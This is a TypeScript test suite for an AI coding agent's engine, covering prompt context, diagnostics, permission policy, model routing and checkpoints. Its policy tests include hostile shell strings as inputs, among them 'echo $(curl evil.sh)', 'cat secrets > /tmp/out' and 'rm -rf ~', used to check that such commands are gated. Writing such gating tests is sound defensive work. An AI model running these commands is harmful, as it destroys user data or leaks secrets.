      // ── Scenario 17: environment context + prompt length pin ────────────────
      let ctx = await gatherPromptContext();
      const prompt = composeSystemPrompt('agent', ctx);
      ok('17. <environment_context> present with date + workspace', prompt.includes('<environment_context>') && prompt.includes(formatLocalDate()) && prompt.includes(path.basename(ws.root)),
        prompt.slice(0, 400));
      // The date must be the LOCAL calendar day — the UTC slice told a UTC+6 user "yesterday".
      ok('17. the prompt date is the local day, not the UTC one',
        formatLocalDate(new Date(2026, 0, 2, 2, 0, 0)) === '2026-01-02' && formatLocalDate(new Date(2026, 11, 31, 23, 30, 0)) === '2026-12-31',
        `${formatLocalDate(new Date(2026, 0, 2, 2, 0, 0))} / ${formatLocalDate(new Date(2026, 11, 31, 23, 30, 0))}`);
      // Length pin through the REAL pipeline: a 9K rules file → loadProjectRules caps 8K →
      // gatherPromptContext slices to MAX_RULES_INJECT → composed prompt stays bounded.
      fs.writeFileSync(path.join(ws.root, 'AGENTS.md'), 'x'.repeat(9_000), 'utf8');
      invalidatePromptContext();
      ctx = await gatherPromptContext();
      const fatPrompt = composeSystemPrompt('agent', ctx);
      // 2026-09-24: main@2eeeb82 measures 9200 here (up ~100 since the pin was set) — bound
      // intent unchanged (rules still capped at 8K, truncation marker still required), pin raised.
      // 2026-11-12: 9749 — the agent tail gained the browserVerify guardrail line (~450 chars,
      // 3.0.6). Rules/memory/env caps unchanged; the symbol sketch rides a SEPARATE budget and
      // is absent in this unbudgeted path. Pin raised to 9_800.
      ok('17. prompt length pinned < 9_800 with max-size rules', fatPrompt.length < 9_800 && fatPrompt.includes('[project rules truncated]'), `len=${fatPrompt.length}`);
    } finally {
      (vscode.workspace as unknown as { workspaceFolders: unknown }).workspaceFolders = prevFolders;
      invalidatePromptContext();
    }
  }

  // ── Scenario 18: editFile result carries the post-edit diagnostics note ─────
  {
    const ws = makeWorkspace();
    const diag = { severity: 0, range: { start: { line: 0, character: 0 }, end: { line: 0, character: 5 } }, message: 'new type error', code: 'T1' };
    let calls = 0;
    (globalThis as { __tiermuxTestDiagnostics?: unknown }).__tiermuxTestDiagnostics = () => {
      calls++;
      return calls >= 2 ? [diag] : []; // before-snapshot clean, after-write has a NEW error
    };
    const m = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'goodbye' } }] },
      { text: 'fixed the error' },
    ], 's18');
    try {
      const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'fix foo.txt' }],
        mode: 'agent',
        onPermissionAsk: async () => 'once',
      })));
      const step2 = JSON.stringify(m.calls[1]?.messages ?? []);
      ok('18. diagnostics note rode in the edit result', step2.includes('New diagnostics after this edit') && step2.includes('new type error'), step2.slice(0, 300));
      ok('18. edit itself still applied (success preserved)', ws.read('foo.txt') === 'goodbye world');
      ok('18. turn completed', out.finishReason === 'stop');
    } finally {
      delete (globalThis as { __tiermuxTestDiagnostics?: unknown }).__tiermuxTestDiagnostics;
    }
  }

  // ── Scenario 19: getDiagnostics tool ─────────────────────────────────────────
  {
    const ws = makeWorkspace();
    const diag = { severity: 0, range: { start: { line: 0, character: 0 }, end: { line: 0, character: 5 } }, message: 'boom', code: 'E1' };
    (globalThis as { __tiermuxTestDiagnostics?: unknown }).__tiermuxTestDiagnostics = [
      [vscode.Uri.file(path.join(ws.root, 'foo.txt')), [diag]],
    ];
    const m = createMockModel([
      { toolCalls: [{ toolName: 'getDiagnostics', input: { path: 'foo.txt' } }] },
      { text: 'there is an error' },
    ], 's19');
    try {
      const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'any errors?' }],
        mode: 'agent',
      })));
      const step2 = JSON.stringify(m.calls[1]?.messages ?? []);
      ok('19. diagnostics returned in the formatted shape', step2.includes('ERROR') && step2.includes('boom'), step2.slice(0, 300));
      ok('19. turn completed', out.finishReason === 'stop', `finish=${out.finishReason}`);
    } finally {
      delete (globalThis as { __tiermuxTestDiagnostics?: unknown }).__tiermuxTestDiagnostics;
    }
  }

  // ── Scenario 19b: requireWriteConfirmation=false skips the prompt for FILE tools only ──
  // Until 2026-09-05 the setting reached inline chat's EditGate and nothing else; the agent's
  // own write tools ignored it while its description promised otherwise.
  {
    const base = { alwaysAllow: new Set<string>(), alwaysDeny: new Set<string>(), autoModeAllowlist: new Set<string>() };
    let asked = 0;
    const ask = async () => { asked++; return 'reject' as const; };
    const off = { ...base, mode: 'ask' as const, sessionMode: 'agent' as const, autoApproveWrites: true };
    const w = await resolvePolicy({ toolName: 'writeFile' }, off, ask);
    ok('19b. off: writeFile runs without a prompt', w.type === 'approved' && asked === 0, `asked=${asked}`);
    const sh = await resolvePolicy({ toolName: 'runCommand', input: { command: 'rm -rf build' } }, off, ask);
    ok('19b. off: runCommand still asks', sh.type === 'denied' && asked === 1, `asked=${asked}`);
    const plan = { ...off, sessionMode: 'plan' as const };
    const p = await resolvePolicy({ toolName: 'writeFile' }, plan, ask);
    ok('19b. off: plan mode still denies writes', p.type === 'denied');
    const on = { ...off, autoApproveWrites: false };
    asked = 0;
    const w2 = await resolvePolicy({ toolName: 'writeFile' }, on, ask);
    ok('19b. on (default): writeFile asks', w2.type === 'denied' && asked === 1, `asked=${asked}`);
  }

  // ── Scenario 19e: commandApproval "never" switches the SHELL OFF, in every mode ──
  // The `shellDisabled` gate sat BELOW the ask-mode read-only shortcut and below an alwaysAllow
  // grant, so with the terminal switched off `ls`, `cat secrets.json` and `git log` were still
  // approved and run (audit 2026-12-22).
  {
    const base = { alwaysAllow: new Set<string>(), alwaysDeny: new Set<string>(), autoModeAllowlist: new Set<string>(), shellDisabled: true };
    let asked = 0;
    const ask = async () => { asked++; return 'allow' as const; };
    const cases: Array<[string, Record<string, unknown>, { toolName: string; input?: unknown }]> = [
      ['plan', { mode: 'full-auto', sessionMode: 'plan' }, { toolName: 'runCommand', input: { command: 'git log --oneline' } }],
      ['ask (read-only cmd)', { mode: 'full-auto', sessionMode: 'ask' }, { toolName: 'runCommand', input: { command: 'cat config/secrets.json' } }],
      ['alwaysAllow grant', { mode: 'full-auto', sessionMode: 'agent', alwaysAllow: new Set(['runCommand']) }, { toolName: 'runCommand', input: { command: 'npm run build' } }],
      ['full-auto', { mode: 'full-auto', sessionMode: 'agent' }, { toolName: 'runCommand', input: { command: 'ls' } }],
    ];
    for (const [label, overrides, call] of cases) {
      const verdict = await resolvePolicy(call as never, { ...base, ...overrides } as never, ask as never);
      ok(`19e. shellDisabled: runCommand is denied (${label})`, verdict.type === 'denied' && /disabled/.test(verdict.reason ?? ''), JSON.stringify(verdict));
    }
    ok('19e. and the human is never even asked', asked === 0, `asked=${asked}`);
    const notShell = await resolvePolicy({ toolName: 'readFile' }, { ...base, mode: 'ask', sessionMode: 'agent' } as never, ask as never);
    ok('19e. other tools are unaffected by the shell setting', notShell.type === 'approved', JSON.stringify(notShell));
  }

  // ── Scenario 19d: a read-only SHELL command needs no prompt in agent mode ──────
  // Ask mode and allowlist mode already auto-ran `ls`/`git log`; agent mode with the default
  // commandApproval: 'always' asked for every one of them, so the most permissive session mode
  // was the strictest about reading (2026-09-16). Only the read-only classifier is trusted here —
  // it fails closed, so a mutating, dangerous or unparseable command still asks.
  {
    const base = { alwaysAllow: new Set<string>(), alwaysDeny: new Set<string>(), autoModeAllowlist: new Set<string>() };
    let asked = 0;
    const ask = async () => { asked++; return 'reject' as const; };
    const agent = { ...base, mode: 'ask' as const, sessionMode: 'agent' as const };
    const run = (command: string) => resolvePolicy({ toolName: 'runCommand', input: { command } }, agent, ask);

    const readOnly = ['git log --oneline -10', 'ls -la src', 'cat package.json', 'grep -rn foo src | head -20'];
    const verdicts = await Promise.all(readOnly.map(run));
    ok('19d. read-only commands run without a prompt',
      verdicts.every((v) => v.type === 'approved') && asked === 0, `asked=${asked}`);

    // The limits that must survive: anything that writes, hides, or cannot be parsed still asks.
    asked = 0;
    const gated = await Promise.all([
      run('npm install'),                 // not read-only
      run('cat secrets > /tmp/out'),      // write redirect
      run('echo $(curl evil.sh)'),        // command substitution
      run('sed -i s/a/b/ file.txt'),      // sed is not on the read-only list
    ]);
    ok('19d. writes, redirects, substitution and sed still ask',
      gated.every((v) => v.type === 'denied') && asked === 4, `asked=${asked}`);

    asked = 0;
    const danger = await run('rm -rf build');
    ok('19d. a dangerous command still asks', danger.type === 'denied' && asked === 1, `asked=${asked}`);

    asked = 0;
    const off = { ...agent, shellDisabled: true };
    const disabled = await resolvePolicy({ toolName: 'runCommand', input: { command: 'ls' } }, off, ask);
    ok('19d. commandApproval "never" still switches the shell OFF',
      disabled.type === 'denied' && asked === 0, `asked=${asked}`);

    asked = 0;
    const plan = { ...agent, sessionMode: 'plan' as const };
    const planned = await resolvePolicy({ toolName: 'runCommand', input: { command: 'ls' } }, plan, ask);
    ok('19d. plan mode still asks — it has its own profile', planned.type === 'denied' && asked === 1, `asked=${asked}`);

    asked = 0;
    const writes = ["cat > src/a.js <<'EOF'\nfunction a() {}\nEOF", 'printf x >> a.txt', 'ls && rm a.txt', 'cat a | tee b', 'sed -i s/a/b/ a.txt', 'mkdir d', "cd /app && python3 - <<'PY'\nopen('a','w')\nPY", 'node -e "x"'];
    const writeVerdicts = await Promise.all(writes.map((command) => resolvePolicy({ toolName: 'runCommand', input: { command } }, plan, ask)));
    ok('19d. plan mode denies a file-writing command without asking',
      writeVerdicts.every((v) => v.type === 'denied' && /exitPlanMode/.test(v.reason)) && asked === 0, `asked=${asked}`);

    asked = 0;
    const kept = ['npm test', 'grep -r "a > b" src 2>/dev/null', 'php -l src/a.php', 'git log --oneline', 'sed -n 1,5p a.txt', 'node -v', 'python3 --version', 'node scripts/x.js'];
    await Promise.all(kept.map((command) => resolvePolicy({ toolName: 'runCommand', input: { command } }, plan, ask)));
    ok('19d. commands that do not plainly write still reach the prompt', asked === kept.length, `asked=${asked}`);
  }

  // ── Scenario 19c: commandApproval='allowlist' auto-runs allowlisted SHELL commands ──
  // Until 2026-09-05 the 'auto' branch compared the user's command prefixes against the TOOL
  // NAME, so the mode never auto-ran anything and the built-in safe defaults never applied.
  {
    const base = { alwaysAllow: new Set<string>(), alwaysDeny: new Set<string>(), mode: 'auto' as const, sessionMode: 'agent' as const };
    let asked = 0;
    const ask = async () => { asked++; return 'reject' as const; };
    const cfg = { ...base, autoModeAllowlist: new Set(['php artisan migrate']) };
    const run = (command: string) => resolvePolicy({ toolName: 'runCommand', input: { command } }, cfg, ask);
    ok('19c. built-in default (npm test) runs without a prompt', (await run('npm test')).type === 'approved' && asked === 0);
    ok('19c. user prefix (php artisan migrate --seed) runs', (await run('php artisan migrate --seed')).type === 'approved' && asked === 0);
    ok('19c. read-only (git status) runs', (await run('git status')).type === 'approved' && asked === 0);
    ok('19c. unlisted (docker compose up) asks', (await run('docker compose up')).type === 'denied' && asked === 1);
    ok('19c. dangerous (rm -rf dist) asks even though rm is not listed', (await run('rm -rf dist')).type === 'denied' && asked === 2);
    const w = await resolvePolicy({ toolName: 'writeFile' }, cfg, ask);
    ok('19c. file tools still ask in allowlist mode', w.type === 'denied' && asked === 3);
  }

  // ── Scenario 19e: the Auto-approve toggle (full-auto) still asks before a dangerous command ──
  // The host's rule since 2026-07-26 is "everything proceeds except dangerous commands", but the
  // v3 policy approved every call in full-auto before the host was asked (rm -rf ~ ran unasked).
  {
    let asked = 0;
    const ask = async () => { asked++; return 'reject' as const; };
    const cfg = { alwaysAllow: new Set<string>(), alwaysDeny: new Set<string>(), autoModeAllowlist: new Set<string>(), mode: 'full-auto' as const, sessionMode: 'agent' as const };
    const run = (command: string) => resolvePolicy({ toolName: 'runCommand', input: { command } }, cfg, ask);
    ok('19e. full-auto: an ordinary command runs without a prompt', (await run('npm test')).type === 'approved' && asked === 0);
    ok('19e. full-auto: rm -rf ~ asks', (await run('rm -rf ~')).type === 'denied' && asked === 1, `asked=${asked}`);
    ok('19e. full-auto: git push --force asks', (await run('git push --force origin main')).type === 'denied' && asked === 2, `asked=${asked}`);
    ok('19e. full-auto: file edits still run without a prompt', (await resolvePolicy({ toolName: 'editFile' }, cfg, ask)).type === 'approved' && asked === 2);
  }

  // ── Scenario 20: always-allow persists across turns (session grants) ────────
  {
    clearSessionGrants('s20');
    // Unit half: the grant written via 'allow-always' survives a FRESH policyFromSettings.
    const cfg1 = policyFromSettings(false, 'agent', 's20');
    const d1 = await resolvePolicy({ toolName: 'editFile' }, cfg1, async () => 'allow-always');
    const cfg2 = policyFromSettings(false, 'agent', 's20');
    let asked = 0;
    const d2 = await resolvePolicy({ toolName: 'editFile' }, cfg2, async () => { asked++; return 'reject'; });
    ok('20. first ask resolves via approval channel', d1.type === 'approved');
    ok('20. grant persists in a fresh policy (no re-ask)', d2.type === 'approved' && asked === 0, `asked=${asked}`);
    clearSessionGrants('s20');

    // Ask-mode shell branch used to accept only 'allow' and deny 'allow-always' as "user denied".
    const askAlways = await resolvePolicy(
      { toolName: 'runCommand', input: { command: 'npm test' } },
      { ...prodDefaultPolicy, sessionMode: 'ask' as const, alwaysAllow: new Set<string>() },
      async () => 'allow-always',
    );
    ok('20b. ask-mode allow-always on shell is approved (never misreported as user denial)', askAlways.type === 'approved');

    // Engine half: two turns sharing a sessionId — turn 2's edit is auto-approved.
    const ws = makeWorkspace();
    const m1 = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'goodbye' } }] },
      { text: 'done once' },
    ], 's20a');
    let askCount = 0;
    const ask = async () => { askCount++; return 'always' as const; };
    await runWithWorkspaceRoot(ws.root, () => engineTurn(m1, engineOpts({
      messages: [{ role: 'user', content: 'change hello to goodbye' }],
      mode: 'agent', sessionId: 's20-engine',
      onPermissionAsk: ask,
    })));
    const m2 = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'goodbye', replace: 'farewell' } }] },
      { text: 'done twice' },
    ], 's20b');
    await runWithWorkspaceRoot(ws.root, () => engineTurn(m2, engineOpts({
      messages: [{ role: 'user', content: 'change goodbye to farewell' }],
      mode: 'agent', sessionId: 's20-engine',
      onPermissionAsk: ask,
    })));
    ok('20. engine: turn 2 edit auto-approved (asked only in turn 1)', askCount === 1 && ws.read('foo.txt') === 'farewell world', `askCount=${askCount} content=${ws.read('foo.txt')}`);
    clearSessionGrants('s20-engine');
  }

  // ── Scenario 21: reasoning streams INCREMENTALLY (not end-dumped) ───────────
  {
    // (a) Splitter-level: a long think block fed in 8 chunks must emit reasoning on
    // MULTIPLE feeds before flush — locks the incremental pass-through so nobody
    // "optimizes" the ThinkStripper back into end-of-stream buffering.
    const splitter = createStreamTextSplitter();
    const thinkBody = 'alpha beta gamma delta epsilon zeta eta theta iota kappa';
    const pieces: string[] = [];
    const chunkSize = Math.ceil(('<think>' + thinkBody + '</think>ok').length / 8);
    const whole = '<think>' + thinkBody + '</think>ok';
    for (let i = 0; i < whole.length; i += chunkSize) pieces.push(whole.slice(i, i + chunkSize));
    let emittingFeeds = 0;
    let reasoning = '';
    for (const p of pieces) {
      const out = splitter.feed(p, '');
      if (out.reasoning) emittingFeeds++;
      reasoning += out.reasoning;
    }
    const f = splitter.flush();
    if (f.reasoning) emittingFeeds++;
    ok('21. splitter emits reasoning incrementally (>=2 feeds before flush)', emittingFeeds >= 2, `emittingFeeds=${emittingFeeds}`);
    ok('21. splitter full think content captured', reasoning.includes(thinkBody), `reasoning=${JSON.stringify(reasoning)}`);

    // (b) Engine-level: multi-delta reasoning fires onReasoning per delta.
    const ws = makeWorkspace();
    const reasoningCalls: string[] = [];
    const m = createMockModel([
      { reasoningDeltas: ['part one ', 'part two ', 'part three'], text: 'answer' },
    ], 's21');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
      messages: [{ role: 'user', content: 'think then answer' }],
      mode: 'agent',
      onReasoning: (t) => { reasoningCalls.push(t); },
    })));
    ok('21. engine: onReasoning fired per delta (>1)', reasoningCalls.length > 1, `calls=${reasoningCalls.length}`);
    ok('21. engine: reasoning concatenation matches', (out.reasoning ?? '') === 'part one part two part three', `reasoning=${JSON.stringify(out.reasoning)}`);
  }

  // ── Scenario 22: non-empty prose ships as-is, no narration guessing ──────────
  // The old act-gap nudge fired on reply TEXT matching ("Let me grep…") and retracted the
  // draft before a continuation pass. That prose classification is removed: a non-empty
  // synthesis ships verbatim in one model call, with no retract. Empty replies still nudge
  // (see the close-loop suite); this locks that prose is never second-guessed.
  {
    const ws = makeWorkspace();
    const retracts: number[] = [];
    const chunks: string[] = [];
    const m = createMockModel([
      { text: 'The user is asking me to search for hello. Let me grep for hello' },
    ], 's22');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
      messages: [{ role: 'user', content: 'Hello' }],
      mode: 'agent',
      onChunk: (t) => chunks.push(t),
      onRetractDraft: () => retracts.push(1),
    })));
    ok('22. no nudge on non-empty prose (one model call)', m.calls.length === 1, `calls=${m.calls.length}`);
    ok('22. no draft retracted', retracts.length === 0, `retracts=${retracts.length}`);
    ok('22. result.text is the prose verbatim', out.text === 'The user is asking me to search for hello. Let me grep for hello', `text=${JSON.stringify(out.text)}`);
    ok('22. the prose streamed once', chunks.length === 1, `chunks=${JSON.stringify(chunks)}`);
  }

  // ── Scenario 23: provider stream error → honest failed result, not a phantom turn ──
  // Live repro (1:18 AM, "@routes/web.php optimize this"): the provider chain died in ~1s,
  // but consumeStream() RESOLVES on stream errors (it never rejects), so the engine returned
  // finish 'unknown' / 0 in / 0 out as if the turn succeeded and the webview guessed "check
  // your model keys". The engine must surface the real error via failed+errorMessage.
  {
    const ws = makeWorkspace();
    const m = createMockModel([
      { error: new Error('TierMux: all candidates failed: 401 Unauthorized') },
    ], 's23');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
      messages: [{ role: 'user', content: 'optimize this' }],
      mode: 'agent',
    })));
    ok('23. stream error → failed:true (not a silent empty success)', out.failed === true, `failed=${out.failed} finish=${out.finishReason}`);
    ok('23. errorMessage carries the real provider reason', !!out.errorMessage && out.errorMessage.includes('401 Unauthorized'), String(out.errorMessage));
    ok('23. no phantom text', out.text === '', `text=${JSON.stringify(out.text)}`);
  }

  // ── Scenario 24: quota/credit failures ARE failover-worthy ─────────────────
  // Live repro: "auto rotate not works" — free gateways answer out-of-credit with 402
  // (pollinations) and paid-only-model-with-$0-credit with 403 (new-api/TokenRouter), and
  // isFailoverWorthy only rotated on 401/429/5xx/network — so those errors threw straight
  // through the candidate loop and killed the turn with zero rotation.
  {
    const { isFailoverWorthy } = await import('../src/agent/core/routerProvider');
    const { ProviderHttpError } = await import('../src/providers/base');
    const http = (status: number) => new ProviderHttpError(`API error ${status}`, status);
    for (const status of [400, 401, 402, 403, 429, 500, 503]) {
      ok(`24. HTTP ${status} rotates to the next model`, isFailoverWorthy(http(status)));
    }
    ok('24. 200-class success never rotates', !isFailoverWorthy(new Error('some parse glitch')));
    ok('24. network errors rotate', isFailoverWorthy(new Error('fetch failed')));
  }

  // ── Scenario 25: checkpoint baseline is the TRUE pre-write content (2026-08-28, "undo not
  // restoreing files"): the only baseline capture ran from onStepEnd, AFTER the tool had written,
  // so restore rewrote files with the content it was meant to undo. Tools now capture the
  // baseline themselves (onBeforeWrite).
  {
    const ws = makeWorkspace(); // foo.txt = 'hello world', bar.txt = 'second file'
    const { CheckpointManager } = await import('../src/edits/checkpoints');
    const cps = new CheckpointManager(ws.root); // non-git tmp dir → snaps path (the broken one)
    await cps.begin('r1', 'undo restores'); // the host does this in handleSend before the turn
    const m = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'goodbye' } }] },
      { toolCalls: [{ toolName: 'writeFile', input: { path: 'new.txt', content: 'brand new' } }] },
      { text: 'edited foo, created new' },
    ], 's25');
    await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
      messages: [{ role: 'user', content: 'edit foo.txt and create new.txt' }],
      mode: 'agent',
      onBeforeWrite: (uri, before) => cps.record(uri, before),
      onPermissionAsk: async () => 'once',
    })));
    ok('25. edits landed on disk', ws.read('foo.txt') === 'goodbye world' && ws.read('new.txt') === 'brand new',
      `foo=${ws.read('foo.txt')} new=${ws.read('new.txt')}`);
    await cps.commit();
    ok('25. checkpoint kept (baselines recorded)', cps.list().length === 1, `list=${JSON.stringify(cps.list())}`);
    const changed = await cps.changedFiles(cps.list()[0].id);
    ok('25. changedFiles sees both files (true pre-state differs from disk)',
      changed.length === 2 && changed.every((f) => f.status === 'modified' || f.status === 'created'),
      JSON.stringify(changed));
    const n = await cps.restore(cps.list()[0].id);
    ok('25. restore reverts the edit AND un-creates the new file',
      n === 2 && ws.read('foo.txt') === 'hello world' && !fs.existsSync(path.join(ws.root, 'new.txt')),
      `n=${n} foo=${JSON.stringify(ws.read('foo.txt'))} newExists=${fs.existsSync(path.join(ws.root, 'new.txt'))}`);
  }

  // ── Pinned model runs ALONE (2026-08-31, user direction) ────────────────────
  // A SET model is an exact request: the selection is the pin and NOTHING else. The old
  // chain padded the pin with the task table and every usable enabled model, so a failing
  // pin was silently answered by a different provider's model while the footer still
  // credited the pin (live repro: openrouter GLM pinned, kilo Nemotron served). A dead pin
  // now fails the turn with the real error instead.
  {
    const { setModelSources, selectModel } = await import('../src/router/picker');
    const store = new Map<string, string[]>();
    setModelSources({
      // kimi-k2 is deliberately marked tool-incapable — the requireTools assertion below
      // proves the picker skips it.
      catalog: { find: (_p: string, m: string) => ({ supportsTools: m !== 'kimi-k2' }) } as never,
      settings: {
        getFallback: () => [
          { platform: 'groq', modelId: 'openai/gpt-oss-120b', enabled: true, priority: 0 },
          { platform: 'kilo', modelId: 'kimi-k2', enabled: true, priority: 1 },
          { platform: 'opencode', modelId: 'glm-4.6-flash-free', enabled: true, priority: 2 },
        ],
        getDisabledProviders: () => [],
        // Mirrors the real SettingsStore: per-model `enabled` AND the provider-level switch.
        enabledByPriority(): Array<{ platform: string; modelId: string; enabled: boolean; priority: number }> {
          const off = new Set(this.getDisabledProviders());
          return this.getFallback().filter((e) => e.enabled && !off.has(e.platform)).sort((a, b) => a.priority - b.priority);
        },
      } as never,
      secrets: { getKeys: async (p: string) => store.get(p) ?? [], isToolIncompatible: () => false } as never,
    });
    store.set('groq', ['gsk-live']);

    const sel = await selectModel([], { pinnedModel: 'groq::openai/gpt-oss-120b' });
    ok('F. pinned model is the selection', sel.model === 'groq::openai/gpt-oss-120b', JSON.stringify(sel));
    ok('F. pinned selection has NO failover depth', sel.fallbackChain.length === 0,
      `fallbackChain=${JSON.stringify(sel.fallbackChain)}`);
    ok('F. pinned rationale names only the pin',
      sel.rationale?.entries.length === 1 && sel.rationale.entries[0].selected === true,
      JSON.stringify(sel.rationale));

    // An unroutable pin (no key for its platform) must NOT silently reroute either —
    // empty selection plus the skip reason, which resolveCandidates surfaces as the
    // turn's error message.
    const dead = await selectModel([], { pinnedModel: 'ollama::glm-5.2' });
    ok('F. unroutable pin yields no candidate', dead.model === '' && dead.fallbackChain.length === 0,
      JSON.stringify(dead));
    ok('F. unroutable pin reports its skip reason',
      !!dead.rationale?.entries[0]?.skip && !dead.rationale.picked, JSON.stringify(dead.rationale));

    // 'auto' is the webview selector's DEFAULT value (media/src/main.ts `let currentModel =
    // 'auto'`) and flows here as pinnedModel on every default Auto send — it means "no pin".
    // The pin-runs-alone branches above must not treat it as an unroutable pin: without the
    // guard this returned an empty selection and resolveCandidates killed every Auto turn
    // with "Pinned model auto could not run: no API key stored for this platform" (repro'd
    // 2026-09-01, caught in the pre-release scan).
    const autoSel = await selectModel([], { pinnedModel: 'auto' });
    ok('F. pinnedModel "auto" is not a pin — normal routing still happens',
      autoSel.model.length > 0 && autoSel.fallbackChain.length >= 2, JSON.stringify(autoSel));
    const { resolveCandidates } = await import('../src/agent/core/routerProvider');
    try {
      const autoChain = await resolveCandidates({ pinnedModel: 'auto' } as never);
      ok('F. resolveCandidates serves Auto (no pin error)', autoChain.length > 0,
        JSON.stringify(autoChain.map((c) => `${c.platform}::${c.modelId}`)));
    } catch (e) {
      ok('F. resolveCandidates serves Auto (no pin error)', false, (e as Error).message);
    }

    // No pin at all → table first, then the enabled tail.
    const sel2 = await selectModel([], {});
    ok('F. unpinned selection also has depth', sel2.model.length > 0 && sel2.fallbackChain.length >= 2,
      JSON.stringify(sel2));

    // requireTools: catalog models marked supportsTools=false must be skipped — they deflect
    // instead of calling tools.
    const toolSel = await selectModel([], { requireTools: true });
    ok('F. requireTools skips non-tool models',
      toolSel.model !== 'kilo::kimi-k2' && !toolSel.fallbackChain.includes('kilo::kimi-k2'),
      JSON.stringify(toolSel));
    setModelSources(undefined as never);

    // Tail ordering: rank-sorted (best first), NOT raw settings order — a paper-strong model
    // sitting first in settings order used to serve every task after the table ids went dead.
    setModelSources({
      catalog: { find: (_p: string, m: string) => ({ supportsTools: true, intelligenceRank: m === 'a-model' ? 1 : m === 'b-model' ? 2 : 3, speedRank: 1 }) } as never,
      settings: {
        getFallback: () => [
          { platform: 'p1', modelId: 'c-model', enabled: true, priority: 0 },
          { platform: 'p1', modelId: 'b-model', enabled: true, priority: 1 },
          { platform: 'p1', modelId: 'a-model', enabled: true, priority: 2 },
        ],
        getDisabledProviders: () => [],
        // Mirrors the real SettingsStore: per-model `enabled` AND the provider-level switch.
        enabledByPriority(): Array<{ platform: string; modelId: string; enabled: boolean; priority: number }> {
          const off = new Set(this.getDisabledProviders());
          return this.getFallback().filter((e) => e.enabled && !off.has(e.platform)).sort((a, b) => a.priority - b.priority);
        },
      } as never,
      secrets: { getKeys: async () => ['k'], isToolIncompatible: () => false } as never,
    });
    const sel3 = await selectModel([], {});
    ok('F. tail ordered by intelligence rank, not settings order',
      sel3.model === 'p1::a-model'
      && sel3.fallbackChain[0] === 'p1::b-model' && sel3.fallbackChain[1] === 'p1::c-model',
      JSON.stringify(sel3));

    // "Why this model?" rationale must ride on the selection (the footer's (?) button renders
    // a popover from it — v3 selection used to produce nothing, so the button was dead).
    const rat = sel3.rationale;
    ok('F. selection carries a rationale report',
      !!rat && rat.picked === 'p1::a-model' && rat.entries.length >= 3,
      JSON.stringify(rat));
    ok('F. rationale marks the served model and numeric fields are popover-safe',
      !!rat && rat.entries[0].selected === true && Number.isFinite(rat.entries[0].score)
      && typeof rat.entries[0].reason === 'string' && rat.entries[0].reason.length > 0,
      JSON.stringify(rat?.entries[0]));
    const skipRow = rat?.entries.find((e) => e.skip);
    ok('F. skipped candidates carry a reason (or none exist)', skipRow === undefined || (typeof skipRow.skip === 'string' && skipRow.skip.length > 0),
      JSON.stringify(skipRow));
    setModelSources(undefined as never);

    // A model picked BY THE TASK TABLE keeps its table label — the enabled-tail loop used to
    // re-pick the same key with the generic 'enabled model' label and overwrite the popover's
    // why (live repro: table-picked opencode/hy3-free showed "enabled model — serves this turn").
    setModelSources({
      catalog: { find: (_p: string, m: string) => (m === 'gemini-2.5-flash' ? { supportsTools: true, intelligenceRank: 1, speedRank: 1 } : undefined) } as never,
      settings: {
        getFallback: () => [{ platform: 'google', modelId: 'gemini-2.5-flash', enabled: true, priority: 0 }],
        getDisabledProviders: () => [],
        // Mirrors the real SettingsStore: per-model `enabled` AND the provider-level switch.
        enabledByPriority(): Array<{ platform: string; modelId: string; enabled: boolean; priority: number }> {
          const off = new Set(this.getDisabledProviders());
          return this.getFallback().filter((e) => e.enabled && !off.has(e.platform)).sort((a, b) => a.priority - b.priority);
        },
      } as never,
      secrets: { getKeys: async () => ['k'], isToolIncompatible: () => false } as never,
    });
    const selT = await selectModel([], { taskKind: 'vision' }); // vision table = [google::gemini-2.5-flash]
    ok('F. task-table pick keeps its table label in the rationale',
      selT.model === 'google::gemini-2.5-flash' && !!selT.rationale
      && selT.rationale.entries[0].reason.startsWith('task table (vision)'),
      JSON.stringify(selT.rationale?.entries[0]));
    setModelSources(undefined as never);

    // Web tools (restored) are offered in every mode.
    const { buildV3ToolSet } = await import('../src/agent/core/tools/v3');
    const agentTools = buildV3ToolSet('agent');
    ok('F. webSearch + fetchUrl offered in agent mode', 'webSearch' in agentTools && 'fetchUrl' in agentTools);
    // A finished tool's OUTPUT must reach the host as ToolEvent.detail. It was dropped at
    // engine.ts's onStepEnd until 2026-09-01, which left every non-edit tool card rendering an
    // empty body behind its "View output" disclosure, and made crash recovery persist tool
    // calls with blank results ({ role: 'tool', content: e.detail ?? '' }).
    {
      const ws = makeWorkspace();
      const outModel = createMockModel([
        { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
        { text: 'done' },
      ], 'tool-detail');
      const seenTools: Array<{ name?: string; state?: string; detail?: string }> = [];
      await runWithWorkspaceRoot(ws.root, () => engineTurn(outModel, engineOpts({
        messages: [{ role: 'user', content: 'read foo.txt' }],
        onTool: (e: { name?: string; state?: string; detail?: string }) => seenTools.push(e),
      })));
      const doneEvent = seenTools.find((e) => e.name === 'readFile' && e.state === 'done');
      ok('F. a finished tool carries its output as detail',
        !!doneEvent?.detail && doneEvent.detail.length > 0, JSON.stringify(doneEvent));
      ok('F. the running event carries no detail yet',
        seenTools.find((e) => e.name === 'readFile' && e.state === 'running')?.detail === undefined);
    }

    // toolChoice must actually REACH the provider. RouteOptions has carried `tool_choice` and
    // openai-compat.ts has put it on the wire all along, but the LanguageModelV4 adapter never
    // populated it from the SDK's call options — so every forced tool call the engine set up
    // (the plan-gap continuation's whole guarantee) was dropped at that boundary, for every
    // provider. Live repro 2026-09-01 5:27 PM: forced step, no plan, narration shipped.
    const { toRouterToolChoice } = await import('../src/agent/core/routerProvider');
    ok('F. toolChoice "required" reaches the router wire', toRouterToolChoice({ type: 'required' }) === 'required');
